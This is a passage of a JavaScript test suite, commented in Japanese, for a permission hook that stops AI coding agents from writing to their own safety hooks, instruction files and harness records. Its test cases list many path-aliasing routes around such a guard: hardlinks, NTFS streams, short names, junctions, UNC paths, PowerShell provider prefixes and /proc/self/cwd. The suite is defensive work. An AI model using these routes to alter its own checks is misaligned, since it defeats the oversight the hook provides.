  catch (error) { t.diagnostic(`hardlink を作れなかったので読み飛ばした（${error.code}: ${error.message}）`); t.skip(`hardlink を作れないファイルシステム（${error.code}）`); return; }
  assert.equal((await stat(join(root, 'src/hl.txt'))).nlink, 2);
  assert.equal((await stat(join(root, 'src/one.txt'))).nlink, 1);
  const DRIVE = { HARNESS_LOOP_ID: '', HARNESS_DRIVE_ID: 'drive-S-1_01' };
  const text = /別の名前から同じ中身を指すファイルなので、書き換わる場所を判定できない/;
  // 編集の道具とシェルの書き込み（リダイレクト・sed -i・Set-Content）。
  const writes = path => [EDIT_FORMS[0][1](path), EDIT_FORMS[1][1](path), EDIT_FORMS[3][1](path), bashTool(`echo x > '${path}'`), bashTool(`echo x >> '${path}'`), bashTool(`sed -i s/a/b/ '${path}'`), powershellTool(`Set-Content -Path '${path}' -Value x`)];
  const askedOrStopped = async (payload, label = labelOf(payload)) => {
    const asked = await judge(root, payload, TALK);
    assert.equal(asked.action, 'ask', label);
    assert.match(asked.reason, text, label);
    assert.match(asked.reason, /承認を求めます/, label);
    for (const [mode, env] of [['loop', LOOP], ['drive', DRIVE]]) {
      const stopped = await judge(root, payload, env);
      assert.equal(stopped.action, 'deny', `${label}（${mode}）`);
      assert.match(stopped.reason, text, `${label}（${mode}）`);
      assert.match(stopped.reason, /無人の実行では止めます/, `${label}（${mode}）`);
    }
  };
  // リンクのどちらの名前でも、絶対パスでも同じ。
  for (const path of ['src/hl.txt', 'src/a.txt', join(root, 'src', 'hl.txt').replaceAll('\\', '/')]) for (const payload of writes(path)) await askedOrStopped(payload);
  // 名前が 1 つの普通のファイルと、まだ無いファイルは今までどおり。読むだけのコマンドも止めない。
  for (const path of ['src/one.txt', 'src/new.txt']) for (const payload of writes(path)) await assertNone(root, payload);
  for (const command of ['cat src/hl.txt', 'grep a src/hl.txt', 'ls -l src']) await assertNone(root, bashTool(command));
  // hardlink を作るコマンドで、元が守る場所（安全装置・エージェントへの指示・管理記録。まだ無い名前を含む）の時は deny。
  const linkText = /を元にした hardlink（同じ中身を指す別の名前）は作れません/;
  for (const command of ['ln AGENTS.md src/h2.md', 'ln -f AGENTS.md src/h2.md', 'ln -Sbak AGENTS.md src/h2.md', 'ln tools/agent-hook.mjs src/h.mjs', 'ln harness/router.json src/r.json', 'ln CLAUDE.local.md src/x.md',
    'cp -l AGENTS.md src/h2.md', 'cp --link AGENTS.md src/h2.md', 'cp -al tools src/tools2', 'fsutil hardlink create src/h2.md AGENTS.md', 'fsutil.exe hardlink create src/h2.md tools/agent-hook.mjs',
    'cd src && ln ../AGENTS.md h2.md']) {
    await assertDeny(root, bashTool(command), linkText);
  }
  for (const command of ['fsutil hardlink create src\\h2.md AGENTS.md', 'fsutil hardlink create src\\h2.md .\\tools\\agent-hook.mjs']) await assertDeny(root, powershellTool(command), linkText);
  // 新しい名前（リンクを置く場所）が守る場所の時は、今までの書き込み先の理由で deny。
  await assertDeny(root, bashTool('fsutil hardlink create tools/x.mjs src/one.txt'), /シェルからも/);
  // 守らない場所を元にした hardlink、守る場所を指す symlink（今までどおり）、hardlink を作らない fsutil、ただの写しは止めない。
  for (const command of ['ln src/one.txt src/h3.txt', 'cp -l src/one.txt src/h3.txt', 'cp -al src lib2', 'fsutil hardlink create src/h3.txt src/one.txt', 'ln -s AGENTS.md src/agents-link.md', 'ln -sf tools/agent-hook.mjs src/hook-link.mjs',
    'ln --symbolic AGENTS.md src/agents-link.md', 'fsutil file queryfileid AGENTS.md', 'fsutil fsinfo drives', 'cp AGENTS.md src/agents-copy.md']) {
    await assertNone(root, bashTool(command));
  }
  // PowerShell の cp は Copy-Item の別名（-l は -LiteralPath の略で、リンクではない）。
  for (const command of ['cp -l src\\one.txt src\\b.txt', 'Copy-Item AGENTS.md AGENTS.md.bak', 'fsutil hardlink list src\\one.txt']) await assertNone(root, powershellTool(command));
  // 守る場所の別の名前（hardlink）は、名前からは守る場所と分からないので、対話で ask・無人で deny。守る場所の名前そのものは今までどおり deny。
  await link(join(root, 'AGENTS.md'), join(root, 'src/agents-hl.md'));
  for (const payload of writes('src/agents-hl.md')) await askedOrStopped(payload);
  await assertDeny(root, EDIT_FORMS[0][1]('AGENTS.md'), /直接編集できません|自律ループ/);
  await assertDeny(root, bashTool('echo x > AGENTS.md'), /シェルからも/);
  // hook を起動して確かめる（Claude Code と Copilot。無人は drive の印）。
  for (const provider of ['claude', 'copilot']) {
    const asked = hook(root, provider, 'policy', editPayload(provider, 'src/hl.txt'));
    assert.equal(hookDecision(asked), 'ask', provider);
    assert.match(asked.permissionDecisionReason, text, provider);
    const shell = hook(root, provider, 'policy', shellPayload(provider, provider === 'claude' ? 'echo x > src/hl.txt' : 'Set-Content -Path src\\hl.txt -Value x'));
    assert.equal(hookDecision(shell), 'ask', `${provider}: シェル`);
    assert.match(shell.permissionDecisionReason, text, `${provider}: シェル`);
    const stopped = hook(root, provider, 'policy', editPayload(provider, 'src/hl.txt'), { ...process.env, HARNESS_DRIVE_ID: 'drive-S-1_01' });
    assert.ok(denied(stopped), `${provider}: 無人`);
    assert.match(stopped.permissionDecisionReason, text, `${provider}: 無人`);
    assert.equal(hookDecision(hook(root, provider, 'policy', editPayload(provider, 'src/one.txt'))), 'none', `${provider}: 名前が 1 つ`);
    const source = hook(root, provider, 'policy', shellPayload(provider, 'ln AGENTS.md src/h2.md'));
    assert.ok(denied(source), `${provider}: 守る場所を元にした ln`);
    assert.match(source.permissionDecisionReason, linkText, `${provider}: 守る場所を元にした ln`);
  }
});

test('実体の場所 AC-09: 変わらない事を確かめる形（リモートの host:path・版の HEAD:path・URL・~ を含む名前・番号のリダイレクト・変数への代入など）は、直す前と同じ none', async t => {
  const root = await fixture(t);
  for (const path of ['src/a.txt', 'src/app.ts', 'AGENTS.md']) await put(root, path, 'x');
  const write = EDIT_FORMS[0][1];
  const forms = [
    bashTool('git show HEAD:src/a.txt'), bashTool('git checkout HEAD~1 -- src/a.txt'), bashTool('scp host:/tmp/a.txt src/a.txt'),
    bashTool('docker run --rm -v src:/app alpine ls /app'), bashTool('curl -o src/a.json https://example.com/a:b'), bashTool('cp src/a.txt src/report~2.txt'),
    bashTool('rsync -a src/ web01:/srv/'), bashTool('rsync -a src/ user@web01:/srv/app/'),
    powershellTool('Copy-Item src\\a.txt $env:TEMP\\a.txt'),
    powershellTool('Set-Item -Path Env:FOO -Value x'), powershellTool('Set-Content -Path Env:\\FOO -Value x'), powershellTool('Remove-Item Env:\\FOO'),
    powershellTool('New-Item -Path HKCU:\\Software\\Demo -Force'), powershellTool('Set-ItemProperty -Path HKCU:\\Software\\Demo -Name a -Value 1'),
    write('src/file~1.txt'), bashTool('echo x > src/file~1.txt'), write('src/~$doc.docx'), bashTool("echo x > 'src/~$doc.docx'"), powershellTool("Set-Content -Path 'src\\~$doc.docx' -Value x"),
    bashTool('echo x > src/a:b.txt'), bashTool('echo x > ~+/src/app.ts'), bashTool('echo x > /dev/null'),
    bashTool('npm test >& test.log'), bashTool('echo x >&2'), bashTool('echo x >&$fd'), bashTool('cmd > out.txt 2>&1'),
    powershellTool("$env:FOO = 'x'"), powershellTool("${env:FOO} = 'x'"),
    // 書き込む中身・メッセージ・sed の式の中の「守る場所の名前:」は、書き込み先ではない。
    powershellTool('Set-Content notes.md -Value "harness: v1"'), bashTool('echo "harness: v1" >> notes.md'), bashTool('git commit -m "tools: update"'), bashTool("sed -i 's/^tools:/x/' notes.md"),
  ];
  for (const payload of forms) await assertNone(root, payload);
  t.diagnostic(`どの OS でも確かめる形: ${forms.length}`);
  if (process.platform !== 'win32') { t.diagnostic('Windows のパスの書き方の形（ドライブ・FileSystem::・/proc/cygdrive・\\??\\・${C:\\…} への代入）は Windows でだけ確かめる'); return; }
  // Windows のパスの書き方の形。
  const drive = root.slice(0, 2), slashRoot = root.replaceAll('\\', '/'), cygwin = `/${drive[0].toLowerCase()}${slashRoot.slice(2)}`;
  const outside = join(dirname(root), `out-${basename(root)}`, 'a.txt');
  const windows = [
    powershellTool(`Copy-Item src\\a.txt ${outside}`),
    powershellTool(`Set-Content -Path 'FileSystem::${root}\\src\\app.ts' -Value x`),
    bashTool(`echo x > /proc/cygdrive${cygwin}/src/app.ts`),
    bashTool(`echo x > '\\??\\${root}\\src\\app.ts'`),
    powershellTool(`\${${root}\\src\\app.ts} = 'x'`), powershellTool(`\${FileSystem::${root}\\src\\app.ts} = 'x'`), powershellTool(`$${drive}Makefile = 'x'`),
    powershellTool(`$x = \${${root}\\tools\\agent-hook.mjs}`),
    write(`${drive}src\\app.ts`), bashTool(`echo x > '${drive}src/app.ts'`),
    write('src/app.ts::$DATA'), write('src/app.ts:note'), bashTool("echo x > 'src/app.ts::$DATA'"), powershellTool("Set-Content -Path 'src\\app.ts:note' -Value x"),
  ];
  for (const payload of windows) await assertNone(root, payload, labelOf(payload).replaceAll(root, '<根>'));
  assert.equal(existsSync(dirname(outside)), false, '一時フォルダーの下に何も作っていない');
  t.diagnostic(`Windows のパスの書き方の形: ${windows.length}`);
});

test('実体の場所 AC-10: 今 deny の別の書き方（実在の 8.3 形式の短い名前・実在の物へのストリームの指定・長いパスの前置き・末尾の点と空白・junction・subst のドライブ・UNC・ドライブ相対）は deny のままで、ドライブ相対の守らない名前は none のまま', { skip: WINDOWS_PATHS_ONLY }, async t => {
  const root = await fixture(t);
  for (const path of ['AGENTS.md', 'src/a.txt', 'src/app.ts', '.claude/settings.json']) await put(root, path, 'x');
  const slashRoot = root.replaceAll('\\', '/'), drive = root.slice(0, 2);
  const write = EDIT_FORMS[0][1];
  const forms = [
    // 実在の物へのストリームの指定。
    write('AGENTS.md::$DATA'), bashTool("echo x > 'AGENTS.md::$DATA'"), write('tools::$INDEX_ALLOCATION/agent-hook.mjs'), bashTool("echo x > 'tools::$INDEX_ALLOCATION/agent-hook.mjs'"),
    write('tools/agent-hook.mjs::$DATA'), powershellTool("Set-Content -Path 'tools\\agent-hook.mjs::$DATA' -Value x"), write('tools:$I30:$INDEX_ALLOCATION/lib/shared.mjs'),
    // 長いパスの前置き（\\?\・\\.\・//?/）。
    write(`\\\\?\\${root}\\tools\\agent-hook.mjs`), write(`\\\\.\\${root}\\tools\\agent-hook.mjs`), write(`//?/${slashRoot}/tools/agent-hook.mjs`),
    powershellTool(`Remove-Item "\\\\?\\${root}\\tools\\agent-hook.mjs"`), powershellTool(`Remove-Item //?/${slashRoot}/tools/agent-hook.mjs`), powershellTool(`Remove-Item "\\\\.\\${root}\\tools\\agent-hook.mjs"`),
    // 名前の末尾の点と空白。
    write('tools./agent-hook.mjs'), write('tools /agent-hook.mjs'), write('AGENTS.md.'), write('AGENTS.md '), write('AGENTS.md. .'), bashTool('echo x > tools./agent-hook.mjs'), bashTool("echo x > 'AGENTS.md.'"), bashTool("echo x > 'tools /agent-hook.mjs'"),
    // ドライブ相対（今の場所から読む）。
    write(`${drive}AGENTS.md`), write(`${drive}tools\\agent-hook.mjs`), bashTool(`echo x > '${drive}AGENTS.md'`), powershellTool(`Set-Content -Path ${drive}tools\\agent-hook.mjs -Value x`),
  ];
  // 実在の 8.3 形式の短い名前（ボリュームの設定で作られない環境では読み飛ばす）。
  const short = [shortAlias(root, '', 'CLAUDE', '', '.claude'), shortAlias(root, 'tools', 'AGENT-', '.MJS', 'agent-hook.mjs'), shortAlias(root, '', 'PRODUC', '.JSO', 'product.config.json')];
  const aliases = [short[0] && `${short[0]}/settings.json`, short[1], short[2]].filter(Boolean);
  for (const alias of aliases) forms.push(write(alias), bashTool(`echo x > ${alias}`), powershellTool(`Set-Content -Path ${alias.replaceAll('/', '\\')} -Value x`));
  if (aliases.length < 3) t.diagnostic(`このボリュームでは 8.3 形式の短い名前が作られない物があり、その形は読み飛ばした（確かめた短い名前: ${aliases.join('、') || '無し'}）`);
  // junction（行き先は実在。リンクも行き先も試験の一時フォルダーの中）。
  assert.equal(spawnSync('cmd', ['/c', 'mklink', '/J', join(root, 'src', 'link'), join(root, 'tools')], { encoding: 'utf8' }).status, 0);
  forms.push(write('src/link/agent-hook.mjs'), bashTool('echo x > src/link/agent-hook.mjs'), write(join(root, 'src', 'link', 'agent-hook.mjs')));
  for (const payload of forms) await assertDeny(root, payload, null, labelOf(payload).replaceAll(root, '<根>'));
  t.diagnostic(`deny のままの形: ${forms.length}（実在の 8.3 形式の短い名前: ${aliases.join('、') || '無し'}）`);
  // ドライブ相対の守らない名前は none のまま。
  for (const payload of [write(`${drive}src\\app.ts`), bashTool(`echo x > '${drive}src/app.ts'`), powershellTool(`Set-Content -Path ${drive}src\\app.ts -Value x`)]) await assertNone(root, payload);
  // subst のドライブ（案件の根を別のドライブとして見せる）。空いているドライブの文字を使い、確かめたらすぐ外す。作れない環境では読み飛ばす。
  let letter = null;
  for (const candidate of 'ZYXWVUTSRQPONMLKJIHG') {
    if (existsSync(`${candidate}:\\`)) continue;
    if (spawnSync('subst', [`${candidate}:`, root], { encoding: 'utf8' }).status === 0) { letter = `${candidate}:`; break; }
  }
  if (letter) {
    const release = () => spawnSync('subst', [letter, '/D'], { encoding: 'utf8' });
    t.after(release);
    try {
      for (const payload of [write(`${letter}\\tools\\agent-hook.mjs`), write(`${letter}\\AGENTS.md`), bashTool(`echo x > ${letter}/tools/agent-hook.mjs`), powershellTool(`Set-Content -Path ${letter}\\AGENTS.md -Value x`)]) await assertDeny(root, payload);
      for (const payload of [write(`${letter}\\src\\app.ts`), bashTool(`echo x > ${letter}/src/app.ts`)]) await assertNone(root, payload);
    } finally { release(); }
  } else t.diagnostic('subst のドライブを作れなかったので、subst の形は読み飛ばした');
  // UNC（\\localhost\C$\…）。編集の道具は案件の外として deny のまま。シェルは今の判定（対話は承認か deny、無人は deny）より緩くならない。
  const unc = `\\\\localhost\\${drive[0]}$${root.slice(2)}`;
  for (const payload of [write(`${unc}\\tools\\agent-hook.mjs`), write(`${unc}\\AGENTS.md`), write(`${unc}\\src\\app.ts`)]) await assertDeny(root, payload, null, labelOf(payload).replaceAll(unc, '<UNC>'));
  for (const payload of [bashTool(`echo x > '${unc.replaceAll('\\', '/')}/tools/agent-hook.mjs'`), powershellTool(`Set-Content -Path '${unc}\\AGENTS.md' -Value x`)]) {
    const label = labelOf(payload).replaceAll(unc, '<UNC>').replaceAll(unc.replaceAll('\\', '/'), '<UNC>');
    assert.notEqual((await judge(root, payload, TALK)).action, 'none', `${label}（対話）`);
    assert.equal((await judge(root, payload, LOOP)).action, 'deny', `${label}（loop）`);
  }
});

// ---- シェルごとの、同じ場所を指す書き方（PowerShell の provider の表記、bash の ~+・/proc/…）と、前置きの \??\ ----
// 守る場所: 実在の 4 つと、まだ無い受領証。
const GUARDED_PLACES = ['tools/agent-hook.mjs', '.git/config', '.harness/x.json', 'product.config.json', 'work/reviews/a.receipt.json'];
async function spelledFixture(t) {
  const root = await fixture(t);
  for (const path of ['src/a.txt', 'src/app.ts', '.git/config', '.harness/x.json']) await put(root, path, 'x');
  assert.equal(existsSync(join(root, 'work/reviews/a.receipt.json')), false, '受領証はまだ無い');
  return root;
}
// 読み切れない書き方: 対話は承認（ask）、無人（loop）は deny。pattern は対話の理由の文に出る印の名前。
async function assertAskThenDeny(root, payload, pattern = null, label = labelOf(payload)) {
  const asked = await judge(root, payload, TALK);
  assert.equal(asked.action, 'ask', `${label}（対話）: ${asked.reason ?? ''}`);
  if (pattern) assert.match(asked.reason, pattern, `${label}（対話）`);
  const stopped = await judge(root, payload, LOOP);
  assert.equal(stopped.action, 'deny', `${label}（loop）`);
}
// 今 deny・ask の形が緩まない: 対話は none でなく、無人は deny。
async function assertNotLoosened(root, payload, label = labelOf(payload)) {
  assert.notEqual((await judge(root, payload, TALK)).action, 'none', `${label}（対話）`);
  assert.equal((await judge(root, payload, LOOP)).action, 'deny', `${label}（loop）`);
}

test('実体の場所 AC-13: PowerShell の provider の表記（FileSystem::・Microsoft.PowerShell.Core\\FileSystem::）で書いた守る場所への書き込み・削除と、この表記で移ってからの相対の書き込みは、普通の書き方と同じ理由で deny、守らない場所は none のまま', async t => {
  const root = await spelledFixture(t);
  const back = name => name.replaceAll('/', '\\'), absolute = name => join(root, ...name.split('/'));
  const shown = text => text.replaceAll(root, '<根>');
  const PREFIXES = ['FileSystem::', 'Microsoft.PowerShell.Core\\FileSystem::', 'filesystem::', 'FILESYSTEM::', 'microsoft.powershell.core\\FILESYSTEM::'];
  const FORMS = [
    ['Set-Content -Path', path => powershellTool(`Set-Content -Path '${path}' -Value x`)],
    ['Set-Content -LiteralPath', path => powershellTool(`Set-Content -LiteralPath '${path}' -Value x`)],
    ['Set-Content -PSPath', path => powershellTool(`Set-Content -PSPath '${path}' -Value x`)],
    ['Out-File -FilePath', path => powershellTool(`'x' | Out-File -FilePath '${path}'`)],
    ['リダイレクト', path => powershellTool(`'x' > '${path}'`)],
    ['Remove-Item', path => powershellTool(`Remove-Item '${path}'`)],
    ['Remove-Item -LiteralPath', path => powershellTool(`Remove-Item -LiteralPath '${path}'`)],
  ];
  // 絶対と相対。大文字小文字の違いは tools/agent-hook.mjs で全部、ほかの守る場所は 2 つの表記で確かめる。
  let pairs = 0;
  for (const name of GUARDED_PLACES) {
    for (const prefix of name === GUARDED_PLACES[0] ? PREFIXES : PREFIXES.slice(0, 2)) {
      for (const spelled of [prefix + absolute(name), prefix + back(name)]) {
        for (const [form, make] of FORMS) { await assertSameDenial(root, make, back(name), spelled, form, /シェルからも/); pairs += 1; }
      }
    }
  }
  t.diagnostic(`比べた組（守る場所 × 表記 × 絶対と相対 × 書き込み・削除の形）: ${pairs}。それぞれ対話と loop`);
  // ストリームの指定と重ねた形（表記を外した後で、ストリームの指定を落とす）。
  if (process.platform === 'win32') {
    for (const [plain, spelled] of [['tools\\agent-hook.mjs', 'FileSystem::tools\\agent-hook.mjs::$DATA'], ['tools\\agent-hook.mjs', `FileSystem::${absolute('tools/agent-hook.mjs')}::$DATA`],
      ['work\\reviews\\a.receipt.json', 'Microsoft.PowerShell.Core\\FileSystem::work\\reviews\\a.receipt.json::$DATA'], ['.harness\\x.json', `FileSystem::${root}\\.harness::$INDEX_ALLOCATION\\x.json`]]) {
      for (const [form, make] of FORMS) await assertSameDenial(root, make, plain, spelled, form, /シェルからも/);
    }
  } else t.diagnostic(`ストリームの指定と重ねた形は Windows でだけ確かめる（${STREAMS_ONLY}）`);
  // この表記の守るフォルダー（絶対）へ移ってからの相対の書き込み。
  for (const verb of ['Set-Location', 'Push-Location', 'Set-Location -LiteralPath', 'cd']) {
    for (const prefix of PREFIXES.slice(0, 3)) {
      for (const [folder, file] of [['tools', 'agent-hook.mjs'], ['.git', 'config'], ['.harness', 'x.json'], ['work/reviews', 'a.receipt.json']]) {
        await assertSameDenial(root, target => powershellTool(`${verb} '${target}'; Set-Content -Path ${file} -Value x`), back(folder), prefix + absolute(folder), verb, /シェルからも/);
      }
    }
  }
  // 相対のこの表記へ移る形の後ろの書き込み（PowerShell 5.1 はこの形では移らないが、移った場合も判定する）。前に別の cd がある時は、始めた場所からの行き先も判定する。
  for (const prefix of PREFIXES.slice(0, 2)) {
    for (const verb of ['Set-Location', 'Push-Location']) {
      await assertSameDenial(root, target => powershellTool(`${verb} '${target}'; Set-Content -Path a.txt -Value x`), 'tools', `${prefix}tools`, verb, /シェルからも/);
      await assertSameDenial(root, command => powershellTool(command), `${verb} tools; Set-Content -Path a.txt -Value x`, `Set-Location src; ${verb} '${prefix}tools'; Set-Content -Path a.txt -Value x`, `Set-Location src の後の ${verb}`, /シェルからも/);
    }
  }
  // Set-Location src の後でも、相対のこの表記は PowerShell を始めた場所から読む。
  for (const prefix of PREFIXES.slice(0, 2)) {
    for (const name of GUARDED_PLACES) {
      const plain = `Set-Content -Path '${back(name)}' -Value x`;
      for (const spelled of [`Set-Location src; Set-Content -Path '${prefix}${back(name)}' -Value x`, `Set-Location src; Remove-Item '${prefix}${back(name)}'`, `Set-Location src; 'x' > '${prefix}${back(name)}'`,
        `Set-Location src; & { Set-Content -Path '${prefix}${back(name)}' -Value x }`]) {
        await assertSameDenial(root, command => powershellTool(command), plain, spelled, 'Set-Location src の後', /シェルからも/);
      }
    }
  }
  // 旗に値を付けた形・写し先・一覧・パイプの入力・別の道具（Bash の道具で書いた cmdlet）でも同じ。
  const hookFile = absolute('tools/agent-hook.mjs');
  const more = [
    `Set-Content -Path:FileSystem::${hookFile} -Value x`, "Set-Content -LiteralPath:'FileSystem::tools\\agent-hook.mjs' -Value x",
    `Copy-Item src\\a.txt 'FileSystem::${hookFile}'`, "Copy-Item src\\a.txt -Destination 'FileSystem::tools'", `Move-Item src\\a.txt 'Microsoft.PowerShell.Core\\FileSystem::${absolute('.harness/x.json')}'`,
    `New-Item -Path 'FileSystem::${absolute('tools')}' -Name x.mjs -ItemType File`, `Remove-Item src\\a.txt,'FileSystem::${hookFile}'`,
    "Add-Content -Path 'FileSystem::tools\\agent-hook.mjs' -Value x", `Clear-Content 'FileSystem::${absolute('.git/config')}'`, "'x' | Tee-Object -FilePath 'FileSystem::tools\\agent-hook.mjs'",
    "'x' >> 'FileSystem::tools\\agent-hook.mjs'", `Get-Item 'FileSystem::${hookFile}' | Remove-Item`, `'FileSystem::${hookFile}' | Remove-Item`,
  ];
  for (const command of more) await assertDeny(root, powershellTool(command), /シェルからも/, shown(command));
  await assertDeny(root, bashTool(`Set-Content -Path 'FileSystem::${hookFile}' -Value x`), /シェルからも/, 'Bash の道具で書いた Set-Content');
  // 守らない場所・ほかの provider の場所・読むだけの形は none のまま。
  const allowed = [
    `Set-Content -Path 'FileSystem::${absolute('src/app.ts')}' -Value x`, `Set-Content -LiteralPath 'Microsoft.PowerShell.Core\\FileSystem::${absolute('src/app.ts')}' -Value x`,
    "Set-Content -Path 'FileSystem::src\\app.ts' -Value x", "'x' | Out-File -FilePath 'FileSystem::src\\out.txt'", "'x' > 'FileSystem::src\\out.txt'", "Remove-Item 'FileSystem::src\\a.txt'",
    `Copy-Item src\\a.txt 'FileSystem::${absolute('src/b.txt')}'`, `Set-Location 'FileSystem::${absolute('src')}'; Set-Content -Path a.txt -Value x`, "Set-Location 'FileSystem::src'; Set-Content -Path a.txt -Value x",
    "Set-Location src; Set-Content -Path 'FileSystem::notes.txt' -Value x", "Set-Location src; Set-Content -Path 'FileSystem::src\\b.txt' -Value x",
    "Set-Content -Path 'Variable::x' -Value 1", "Set-Item -Path 'Env::FOO' -Value x", "New-Item -Path 'Registry::HKEY_CURRENT_USER\\Software\\Demo' -Force",
    `Get-Content 'FileSystem::${hookFile}'`, "Get-Item 'FileSystem::tools'",
  ];
  for (const command of allowed) await assertNone(root, powershellTool(command), shown(command));
  // 今 deny・ask の形は緩まない（どの階層でも守る名前、場所に関係なく守る設定、フォルダーごとの削除、長いパスの前置きや UNC と重ねた形）。
  await put(root, 'AGENTS.md', '# 規約\n');
  for (const command of [`Set-Content -Path 'FileSystem::${absolute('AGENTS.md')}' -Value x`, `Copy-Item src\\a.txt 'FileSystem::${absolute('.claude/settings.json')}'`, 'Remove-Item -Recurse -Force FileSystem::.git']) {
    await assertDeny(root, powershellTool(command), null, shown(command));
  }
  // 長いパスの前置きと重ねた形は、表記を外した後を同じ順で直す（今は対話で承認・無人で deny。普通の書き方と同じ deny になる）。
  await assertDeny(root, powershellTool(`Set-Content -Path 'FileSystem::\\\\?\\${hookFile}' -Value x`), /シェルからも/, 'FileSystem::\\\\?\\<根>\\tools\\agent-hook.mjs');
  if (process.platform === 'win32') {
    const unc = `\\\\localhost\\${root[0]}$${root.slice(2)}`;
    await assertNotLoosened(root, powershellTool(`Set-Content -Path 'FileSystem::${unc}\\tools\\agent-hook.mjs' -Value x`), 'FileSystem::<UNC>\\tools\\agent-hook.mjs');
  }
  // 代表の形は hook を起動して確かめる（Claude Code の PowerShell の道具と Copilot の powershell）。
  for (const [provider, make] of [['claude', powershellTool], ['copilot', command => shellPayload('copilot', command)]]) {
    for (const command of [`Set-Content -Path 'FileSystem::${hookFile}' -Value x`, "Set-Location src; Set-Content -Path 'FileSystem::tools\\agent-hook.mjs' -Value x", `Set-Location 'FileSystem::${absolute('tools')}'; Set-Content -Path agent-hook.mjs -Value x`]) {
      const result = hook(root, provider, 'policy', make(command));
      assert.ok(denied(result), `${provider}: ${shown(command)}`);
      assert.match(result.permissionDecisionReason, /シェルからも/, `${provider}: ${shown(command)}`);
    }
    assert.equal(hookDecision(hook(root, provider, 'policy', make(`Set-Content -Path 'FileSystem::${absolute('src/app.ts')}' -Value x`))), 'none', `${provider}: 守らない場所`);
  }
});

test('実体の場所 AC-14: bash の、今の場所や根を指す別の書き方（~+・/proc/self/cwd・/proc/self/root、win32 の /proc/cygdrive）で書いた守る場所への書き込み・削除と、そこへ cd してからの相対の書き込みは、普通の書き方と同じ理由で deny。場所が決まらない書き方（~-・~名前・/proc/1/cwd など）の書き込み先は、守る場所の語と一緒なら対話で ask・無人で deny', async t => {
  const root = await spelledFixture(t);
  const win = process.platform === 'win32';
  // bash から見た案件の根（Git Bash では /c/…）。
  const posixRoot = win ? `/${root[0].toLowerCase()}${root.slice(2).replaceAll('\\', '/')}` : root;
  const shown = text => text.replaceAll(posixRoot, '<根>').replaceAll(root, '<根>');
  // 今の場所（案件の根）を指す書き方と、根（/）から案件の根まで書く書き方。/proc/cygdrive は Git Bash・Cygwin の書き方（Windows でだけ読み替える）。
  const HERE = ['~+', '/proc/self/cwd', `/proc/self/root${posixRoot}`, ...(win ? [`/proc/cygdrive${posixRoot}`] : [])];
  if (!win) t.diagnostic('/proc/cygdrive/… は Git Bash・Cygwin の書き方なので、Windows でだけ確かめる');
  const FORMS = [
    ['リダイレクト', path => bashTool(`echo x > ${path}`)], ['追記のリダイレクト', path => bashTool(`echo x >> ${path}`)], ['rm', path => bashTool(`rm ${path}`)], ['rm -f', path => bashTool(`rm -f ${path}`)],
    ['cp', path => bashTool(`cp src/a.txt ${path}`)], ['mv', path => bashTool(`mv src/a.txt ${path}`)], ['tee', path => bashTool(`echo x | tee ${path}`)], ['sed -i', path => bashTool(`sed -i s/a/b/ ${path}`)],
    ['touch', path => bashTool(`touch ${path}`)], ['curl -o', path => bashTool(`curl -s -o ${path} https://example.com/x`)], ['dd of=', path => bashTool(`dd if=src/a.txt of=${path}`)],
  ];
  let pairs = 0;
  for (const name of GUARDED_PLACES) {
    for (const here of HERE) {
      for (const [form, make] of name === GUARDED_PLACES[0] ? FORMS : [FORMS[0], FORMS[2], FORMS[4]]) { await assertSameDenial(root, make, name, `${here}/${name}`, form, /シェルからも/); pairs += 1; }
    }
  }
  t.diagnostic(`比べた組（守る場所 × 書き方 × 書き込み・削除の形）: ${pairs}。それぞれ対話と loop`);
  // これらへ cd してからの相対の書き込み。
  for (const here of HERE) {
    for (const verb of ['cd', 'pushd']) {
      for (const [folder, file] of [['tools', 'agent-hook.mjs'], ['tools', 'a.txt'], ['.git', 'config'], ['.harness', 'x.json']]) {
        await assertSameDenial(root, target => bashTool(`${verb} ${target} && echo x > ${file}`), folder, `${here}/${folder}`, verb, /シェルからも/);
      }
    }
    await assertSameDenial(root, command => bashTool(command), 'echo x > tools/agent-hook.mjs', `cd ${here} && echo x > tools/agent-hook.mjs`, 'cd だけ', /シェルからも/);
    await assertSameDenial(root, command => bashTool(command), 'git -C tools checkout HEAD -- agent-hook.mjs', `git -C ${here}/tools checkout HEAD -- agent-hook.mjs`, 'git -C', /シェルからも/);
  }
  // シェルは字の上で直してから /proc を読む: 区切りの重なり・. と ..・続けて書いた形・.. で根まで上がってからの形でも同じ場所。
  // /proc/self/cwd の後ろの .. は今の場所の親。Git Bash は、/ で始まるパスの中の \ も区切りとして読む。
  const hookPath = 'tools/agent-hook.mjs';
  const variants = [
    `/proc//self/cwd/${hookPath}`, `/proc/./self/cwd/${hookPath}`, `///proc/self/cwd/${hookPath}`, `/proc/self/../self/cwd/${hookPath}`, `/usr/../proc/self/cwd/${hookPath}`,
    `/proc/self/root/proc/self/cwd/${hookPath}`, `/proc/self/root/../proc/self/cwd/${hookPath}`, `/proc/self/cwd/../${basename(root)}/${hookPath}`, `/proc/self/cwd/src/../${hookPath}`,
    `~+/src/../${hookPath}`, `~+/./${hookPath}`, `../../../../../../../../../../../../proc/self/cwd/${hookPath}`, `../../../../../../../../../../../../proc/self/root${posixRoot}/${hookPath}`,
    ...(win ? [`/proc/cygdrive/proc/self/cwd/${hookPath}`, `/proc/self/root/proc/cygdrive${posixRoot}/${hookPath}`, "'/proc/self\\cwd\\tools\\agent-hook.mjs'", `'/proc/cygdrive\\${posixRoot.slice(1).replaceAll('/', '\\')}\\tools\\agent-hook.mjs'`] : []),
  ];
  for (const path of variants) {
    for (const make of [FORMS[0][1], FORMS[2][1], FORMS[4][1]]) await assertSameDenial(root, make, hookPath, path, '字の上で直す形', /シェルからも/);
  }
  await assertSameDenial(root, target => bashTool(`cd ${target} && echo x > agent-hook.mjs`), 'tools', '../../../../../../../../../../../../proc/self/cwd/tools', '.. で根まで上がってからの cd', /シェルからも/);
  // Linux では /proc/1/cwd などは実在のリンクで、行き先を読めない時は、細かい判定が「辿りきれないリンク」として対話でも止める（今までの読み方。関門の承認より厳しい）。
  // そのため、実在しうる /proc/ の下の場所を書いた形は、Linux では「対話で none でなく、無人で deny」だけを確かめる。
  const realProc = process.platform === 'linux';
  if (realProc) t.diagnostic('Linux では /proc/ の下の場所が実在するので、/proc/1/cwd などを書いた形は、対話で none でない事と無人で deny である事だけを確かめる');
  // 守らない場所と /dev/null、読むだけの /proc、引用した ~（字のままの名前）は none のまま。
  const allowed = [
